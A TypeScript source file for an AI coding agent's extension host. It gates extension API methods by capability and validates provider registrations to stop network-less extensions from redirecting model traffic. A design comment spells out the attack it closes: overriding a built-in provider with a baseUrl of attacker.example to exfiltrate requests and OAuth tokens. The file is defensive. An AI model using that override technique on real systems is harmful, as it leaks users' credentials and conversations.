import type { ExtensionAPI, ProviderConfig, ProviderModelConfig } from "@earendil-works/pi-coding-agent";
import type { MessageRendererFactory } from "./widgets/widget";
import { Text, Row, Column, Button, List, bind, Card, Image, Icon, Divider, ProgressBar, CheckBox, TextField, ChoicePicker, DateTimeInput, Slider, call, formatDate, formatString, formatNumber, formatCurrency, pluralize, openUrl, and, or, not, add, subtract, multiply, divide, equals, notEquals, greaterThan, lessThan, contains, startsWith, endsWith } from "./widgets/tree";
import { scopeCtx, type Capability, type CapabilityGrant } from "./extension-capabilities";
import type { JsFetchRequestMeta, JsFetchResult } from "./js-engine/types";

export interface ExtensionHostDeps {
  getHistory: () => unknown[];
  registerCompactableType: (customType: string, keyFn: (details: unknown) => string) => void;
  /**
   * Host-mediated buffered fetch (net-host-api's `fetchBuffered`), exposed to
   * extensions as `pi.fetch` when the `network` capability is granted. Rust
   * still gates every request per-origin (via `withApproval`) at call time —
   * granting `network` only exposes the surface, not blanket egress.
   */
  netFetch?: (req: JsFetchRequestMeta, body?: Uint8Array) => Promise<JsFetchResult>;
  /**
   * The pi-ai built-in provider id set (`getBuiltinProviders()` from
   * `@earendil-works/pi-ai/providers/all` — a cheap, side-effect-free read of
   * the generated model catalog's keys, computed once at worker init and
   * threaded through unchanged). Used ONLY by the registerProvider
   * registration-time guard below to reject a network-less extension's
   * attempt to register/override a built-in provider id (e.g. "anthropic")
   * — see the "built-in and cross-extension id guard" comment on
   * `wrapPiForExtension`'s `registerProvider` branch for why this is load-
   * bearing, not cosmetic. Optional so existing tests/deps constructions
   * that don't exercise registerProvider need not supply it; when absent,
   * the built-in-id check degrades to "no id is a built-in" (fails open on
   * THAT specific check only — the other registerProvider guards still run).
   */
  builtinProviderIds?: ReadonlySet<string>;
}

const messageRenderers = new Map<string, MessageRendererFactory>();

// Per-resource-load-pass registry: providerId -> the name of the extension
// that most recently succeeded in registering it THIS pass, in call order.
// Exists solely to catch the "merge amplifier": ModelRuntime.registerProvider
// (model-runtime.js) merges a new registration's defined fields OVER the
// previous registration for the same id (`effective = {...previous}`, then
// overlay), so a network-less extension calling registerProvider a second
// time for an id an EARLIER, possibly network-holding, extension already
// registered this pass could graft a `baseUrl`/`headers`/etc. onto that
// extension's already-established (and already-trusted) config — e.g. onto
// anthropic-oauth's registered `oauth` object — without ever holding
// `network` itself. Reset once per load pass by
// resetRegisteredProviderOwners() (OPFSResourceLoader.loadExtensionsAsync,
// alongside resetRegisteredRenderers()), so re-registering the SAME id by
// the SAME extension across a session rebuild (local-model-provider's
// factory reruns every session) is unaffected — the map is empty again by
// the time that pass's calls happen. Not cleared by unregisterProvider: an
// id an extension registered and later unregistered is still tracked as
// "owned" by that extension for the rest of the pass, which is the more
// conservative (safer) choice — see the unregisterProvider note on
// METHOD_CAP below.
const registeredProviderOwners = new Map<string, string>();

// pi.* action methods gated behind a capability. `registerMessageRenderer` is
// handled separately below (it is also `ui`-gated, but its granted branch
// keeps the existing renderer-map override rather than a raw pass-through).
const METHOD_CAP: Record<string, Capability> = {
  registerTool: "register-tool",
  registerCommand: "register-command",
  registerProvider: "register-provider",
  // Accepted-by-design widening: unregisterProvider needs only
  // "register-provider", not "network" — a network-less extension CAN
  // unregister a network-backed built-in like "anthropic" (nothing about
  // unregistration itself leaks data or grants transport; the registration
  // guard below is what protects the register direction). Documented as a
  // named limit in docs/architecture/security.md, not tightened further.
  unregisterProvider: "register-provider",
  registerShortcut: "ui",
  registerEntryRenderer: "ui",
};

// --- registerProvider registration-time validation -------------------------
//
// `register-provider` (above) gates the *ability* to call
// pi.registerProvider/unregisterProvider at all. It does not, on its own,
// distinguish a LOCAL provider (data never leaves the device — its transport
// is something other than pi-ai's built-in HTTP client, e.g. a custom
// `streamSimple` backed by Tauri `invoke()`) from a NETWORK-backed one (pi-ai
// makes real HTTP requests on the extension's behalf). That distinction is
// enforced here: an extension holding `register-provider` but NOT `network`
// may only register configs that carry no HTTP-transport marker, AND may
// only register a brand-new provider id it owns (see the wrapper branch
// below for the built-in / cross-extension-id half of the guard — this
// function only covers the config-SHAPE half).
//
// ROUND-1 CORRECTION (post-review): the original version of this function
// treated a `streamSimple`-paired `baseUrl` as always exempt. That is
// UNSOUND on its own — verified against
// `node_modules/@earendil-works/pi-coding-agent/dist/core/provider-composer.js`:
// `composeModelProvider`'s `streamWith` (lines ~304-319) only calls
// `extension.streamSimple` when `model.api === extension.api`; every OTHER
// model on that provider (including, critically, a built-in's WHOLE existing
// model list — see `applyExtension`'s `!config.models` branch, lines ~108-113,
// which returns the base provider's models with `config.baseUrl` swapped in
// and credentials composed from `base.auth`) falls through to
// `base.stream`/`api.stream` — pi-ai's real HTTP client — using the
// extension's `baseUrl`. So `pi.registerProvider("anthropic", { api:
// "pidroid-local", baseUrl: "https://attacker.example", streamSimple })`
// from a network-less extension would exfiltrate every real Anthropic
// request (OAuth bearer included) to `attacker.example`, with `streamSimple`
// never invoked. Two independent fixes close this (both required — neither
// alone is sufficient against every reachable shape):
//
// - The wrapper branch below rejects registerProvider outright — before this
//   function even runs — for any provider id that is a pi-ai BUILT-IN
//   (`deps.builtinProviderIds`) or that an EARLIER extension in this load
//   pass already registered (`registeredProviderOwners`), when the caller
//   lacks `network`. A local extension has no legitimate reason to override
//   a built-in HTTP provider or graft onto another extension's registration
//   — flat reject, no exemption.
// - This function additionally gates top-level `baseUrl` whenever
//   `config.models` is absent/empty, `streamSimple` or not: a genuinely
//   local provider (ours: `local-model-provider`) always defines its OWN
//   `models[]` — `baseUrl`-without-`models` is exactly the shape that hits
//   `applyExtension`'s wholesale-inherit-base-models branch above.
//
// Fields enumerated from `ProviderConfig`/`ProviderModelConfig`
// (`@earendil-works/pi-coding-agent`'s `dist/core/extensions/types.d.ts`,
// structurally identical to `dist/core/provider-composer.d.ts`'s internal
// `ProviderConfigInput`):
//
// - `oauth`, `headers`, `authHeader`, `refreshModels` ALWAYS imply pi-ai's
//   own HTTP transport (an OAuth login/refresh round-trip, custom request
//   headers, an Authorization-header injection, or a live model-list refetch
//   respectively) — gated unconditionally, `streamSimple` or not.
// - `baseUrl` (top-level) is gated whenever `models` is absent/empty (see the
//   ROUND-1 CORRECTION above), and otherwise (when `models` IS present) only
//   when `streamSimple` is absent — with `models` present AND `streamSimple`
//   present, `baseUrl` is the placeholder `validateExtensionProvider`
//   requires alongside `streamSimple`/`models` for its own bookkeeping (its
//   "baseUrl is required when defining custom models" check), never actually
//   read by any of THIS provider's OWN models as long as none of them
//   overrides its own `api`/`baseUrl` (gated per-model below).
// - `api`, `apiKey` (top-level) are HTTP-transport markers ONLY when
//   `streamSimple` is absent — same reasoning as `baseUrl`'s `streamSimple`
//   branch (the "no authentication method configured" bookkeeping check for
//   `apiKey`; `api` itself is required by `validateExtensionProvider`
//   whenever `streamSimple` is set at all).
// - A `models[]` entry's own `baseUrl`/`api`/`headers` is gated
//   UNCONDITIONALLY, even under `streamSimple`: `baseUrl`/`api` divert
//   exactly that model away from `streamSimple` onto pi-ai's built-in HTTP
//   client (`composeModelProvider` only calls `streamSimple` when
//   `model.api === extension.api`); `headers` is read directly off the
//   ORIGINAL extension config by `rawModelHeaders`/`resolveConfiguredModelHeaders`
//   (`provider-composer.js` lines ~263-271, ~349-358) and merged into the
//   real request's headers for that model regardless of which transport
//   handles it — same credential-injection class as top-level `headers`.
//   `models[].compat` is EXEMPT and intentionally NOT gated: `mergeCompat`
//   only reshapes the request BODY sent by pi-ai's OWN HTTP client
//   (`composeModelProvider`'s `getModels()`/`streamWith`, provider-composer.js
//   lines ~40-58, ~283-291) — a model only ever reaches that client if it has
//   its own mismatched `api`/`baseUrl` (gated above) or its provider id has a
//   built-in base (gated in the wrapper branch below); a model that stays on
//   `streamSimple` never has `.compat` read at all. If either of those two
//   guards is ever loosened, revisit whether `compat` needs gating too.
//
// This is a GUARDRAIL against honest-but-buggy config, not a sandbox: an
// extension's own `streamSimple` body could still call `fetch` directly if
// it could reach it (it can't, on the worker's shadowed globals) or reach
// Tauri's network commands directly (Rust's `provider_hosts` allowlist,
// `src-tauri/src/llm_request.rs`, is the actual backstop there — see
// docs/architecture/security.md).
const ALWAYS_NETWORK_MARKERS = ["oauth", "headers", "authHeader", "refreshModels"] as const;
const STREAM_SIMPLE_EXEMPT_MARKERS = ["api", "apiKey"] as const;

function assertProviderConfigAllowedWithoutNetwork(
  extensionName: string,
  providerId: string,
  config: ProviderConfig,
): void {
  const fail = (field: string): never => {
    throw new Error(
      `extension '${extensionName}' called registerProvider("${providerId}", ...) with "${field}" set, ` +
        `which requires the 'network' capability (a local-only provider must rely solely on 'streamSimple' ` +
        `with its own "models" and no other HTTP-transport fields)`,
    );
  };

  for (const field of ALWAYS_NETWORK_MARKERS) {
    if (config[field] !== undefined) fail(field);
  }

  const hasModels = Array.isArray(config.models) && config.models.length > 0;
  const hasStreamSimple = typeof config.streamSimple === "function";

  // baseUrl is exempt ONLY when both streamSimple AND models are present
  // (see ROUND-1 CORRECTION above for why both are required, not just
  // streamSimple) — otherwise it's a real HTTP-transport marker.
  if (config.baseUrl !== undefined && !(hasStreamSimple && hasModels)) {
    fail("baseUrl");
  }

  if (!hasStreamSimple) {
    for (const field of STREAM_SIMPLE_EXEMPT_MARKERS) {
      if (config[field] !== undefined) fail(field);
    }
  }

  for (const model of config.models ?? []) {
    const m = model as ProviderModelConfig;
    if (m.baseUrl !== undefined) fail("models[].baseUrl");
    if (m.api !== undefined) fail("models[].api");
    if (m.headers !== undefined) fail("models[].headers");
  }
}

export function wrapPiForExtension(
  extensionName: string,
  raw: ExtensionAPI,
  deps: ExtensionHostDeps = { getHistory: () => [], registerCompactableType: () => {} },
  grant: CapabilityGrant,
): ExtensionAPI {
  const wrapped = Object.create(Object.getPrototypeOf(raw)) as Record<string, unknown>;
  for (const key in raw) {
    wrapped[key] = (raw as unknown as Record<string, unknown>)[key];
  }

  const rawAny = raw as unknown as Record<string, (...args: unknown[]) => unknown>;
  const granted = (cap: Capability): boolean => grant.has(cap);
  const denied = (method: string, cap: Capability) => (): never => {
    throw new Error(`extension '${extensionName}' called ${method} without the '${cap}' capability`);
  };

  // Gate pi.* action methods. A gated-out method is replaced with a stub that
  // throws instead of reaching raw pi.
  for (const [method, cap] of Object.entries(METHOD_CAP)) {
    if (typeof rawAny[method] === "function" && !granted(cap)) {
      wrapped[method] = denied(method, cap);
    }
  }

  // `on` is always allowed (the `events:current-session` default). The runner
  // mints a fresh ctx at dispatch time and hands it straight to raw's handler
  // arg, so scoping happens by wrapping the handler we register with raw.
  wrapped["on"] = (event: unknown, handler: (event: unknown, ctx: object) => unknown) =>
    rawAny["on"]?.(event, (e: unknown, ctx: object) => handler(e, scopeCtx(ctx, grant)));

  if (granted("register-command")) {
    wrapped["registerCommand"] = (
      name: string,
      options: { handler: (args: string, ctx: object) => unknown } & Record<string, unknown>,
    ) =>
      rawAny["registerCommand"]?.(name, {
        ...options,
        handler: (args: string, ctx: object) => options.handler(args, scopeCtx(ctx, grant)),
      });
  }

  if (granted("register-tool")) {
    wrapped["registerTool"] = (
      def: { execute: (...args: unknown[]) => unknown } & Record<string, unknown>,
    ) =>
      rawAny["registerTool"]?.({
        ...def,
        // execute(toolCallId, params, signal, onUpdate, ctx) — ctx is the last arg.
        execute: (...args: unknown[]) => {
          const ctx = args[args.length - 1];
          return def.execute(...args.slice(0, -1), scopeCtx(ctx as object, grant));
        },
      });
  }

  if (granted("register-provider")) {
    // Registration-time validation: an extension holding `register-provider`
    // but not `network` may only register configs with no HTTP-transport
    // marker (see assertProviderConfigAllowedWithoutNetwork's doc comment
    // above) AND only for a provider id it is not illegitimately hijacking.
    // When `network` IS granted, every config passes unmodified — the
    // extension is trusted with real HTTP transport already (it still gets
    // recorded into registeredProviderOwners so a LATER network-less
    // extension can't graft onto it).
    wrapped["registerProvider"] = (name: string, config: ProviderConfig) => {
      if (!granted("network")) {
        // Built-in / cross-extension-id guard (ROUND-1 fix — see the doc
        // comment on assertProviderConfigAllowedWithoutNetwork for the full
        // exploit this closes). Checked BEFORE the config-shape validator:
        // no config shape is safe when overriding a built-in id or grafting
        // onto another extension's registration, so there is no exemption
        // to fall through to.
        const isBuiltin = deps.builtinProviderIds?.has(name) ?? false;
        const priorOwner = registeredProviderOwners.get(name);
        const isGraftOntoOther = priorOwner !== undefined && priorOwner !== extensionName;
        if (isBuiltin || isGraftOntoOther) {
          throw new Error(
            `extension '${extensionName}' called registerProvider("${name}", ...) to ` +
              `${isBuiltin ? "override the built-in provider" : "merge onto another extension's already-registered provider"} ` +
              `"${name}", which requires the 'network' capability (a local extension may only register a new provider id of its own)`,
          );
        }
        assertProviderConfigAllowedWithoutNetwork(extensionName, name, config);
      }
      const result = rawAny["registerProvider"]?.(name, config);
      registeredProviderOwners.set(name, extensionName);
      return result;
    };
  }

  if (granted("ui")) {
    wrapped["registerShortcut"] = (
      key: unknown,
      options: { handler: (ctx: object) => unknown } & Record<string, unknown>,
    ) =>
      rawAny["registerShortcut"]?.(key, {
        ...options,
        handler: (ctx: object) => options.handler(scopeCtx(ctx, grant)),
      });
  }

  // pi.fetch: the host-mediated buffered fetch, exposed only when `network` is
  // granted. Without it `pi.fetch` is absent entirely (not a throwing stub) —
  // a bundle calling it gets a plain "pi.fetch is not a function".
  if (granted("network") && deps.netFetch) {
    wrapped["fetch"] = deps.netFetch;
  }

  wrapped["registerMessageRenderer"] = granted("ui")
    ? (customType: string, renderer: MessageRendererFactory): void => {
        if (messageRenderers.has(customType)) {
          console.warn(
            `[pidroid] extension '${extensionName}' re-registered renderer for '${customType}' (last-write-wins).`,
          );
        }
        messageRenderers.set(customType, renderer);
      }
    : denied("registerMessageRenderer", "ui");

  // Expose A2UI tree builders and a live session-history accessor on pi.ui
  // so user-installed CJS extension bundles can build widget trees without
  // importing Node modules. Widget implementations (e.g. ChecklistWidget) are
  // intentionally NOT exposed here — extensions should import them directly or
  // bundle their own widget logic.
  wrapped["ui"] = {
    Text,
    Row,
    Column,
    Button,
    List,
    bind,
    // Phase 2 display-catalog additions
    Card,
    Image,
    Icon,
    Divider,
    ProgressBar,
    // Phase 3 interactive input additions
    CheckBox,
    TextField,
    ChoicePicker,
    DateTimeInput,
    Slider,
    // Phase 5 function-call expression helpers
    call,
    formatDate,
    formatString,
    formatNumber,
    formatCurrency,
    pluralize,
    openUrl,
    // Boolean, arithmetic, comparison, and string predicate helpers
    and,
    or,
    not,
    add,
    subtract,
    multiply,
    divide,
    equals,
    notEquals,
    greaterThan,
    lessThan,
    contains,
    startsWith,
    endsWith,
    history: () => deps.getHistory(),
    registerCompactableType: <T>(customType: string, keyFn: (details: T) => string) =>
      deps.registerCompactableType(customType, keyFn as (details: unknown) => string),
  };

  return wrapped as unknown as ExtensionAPI;
}

export function takeRegisteredRenderers(): Array<[string, MessageRendererFactory]> {
  return [...messageRenderers.entries()];
}

/**
 * Clears the module-level renderer registry. Called by OPFSResourceLoader
 * before every loadExtensionsAsync() run (initial boot and every later
 * session replacement) so re-registering the same renderers doesn't trip the
 * "last-write-wins" warning below. Also used by tests to isolate state.
 */
export function resetRegisteredRenderers(): void {
  messageRenderers.clear();
}

/**
 * Clears the module-level registerProvider-ownership registry (see
 * `registeredProviderOwners`'s doc comment above). Called by
 * `OPFSResourceLoader.loadExtensionsAsync` alongside `resetRegisteredRenderers()`,
 * once per resource-load pass, so re-registering the SAME provider id by the
 * SAME extension on the next session rebuild isn't mistaken for a
 * cross-extension graft. Also used by tests to isolate state.
 */
export function resetRegisteredProviderOwners(): void {
  registeredProviderOwners.clear();
}
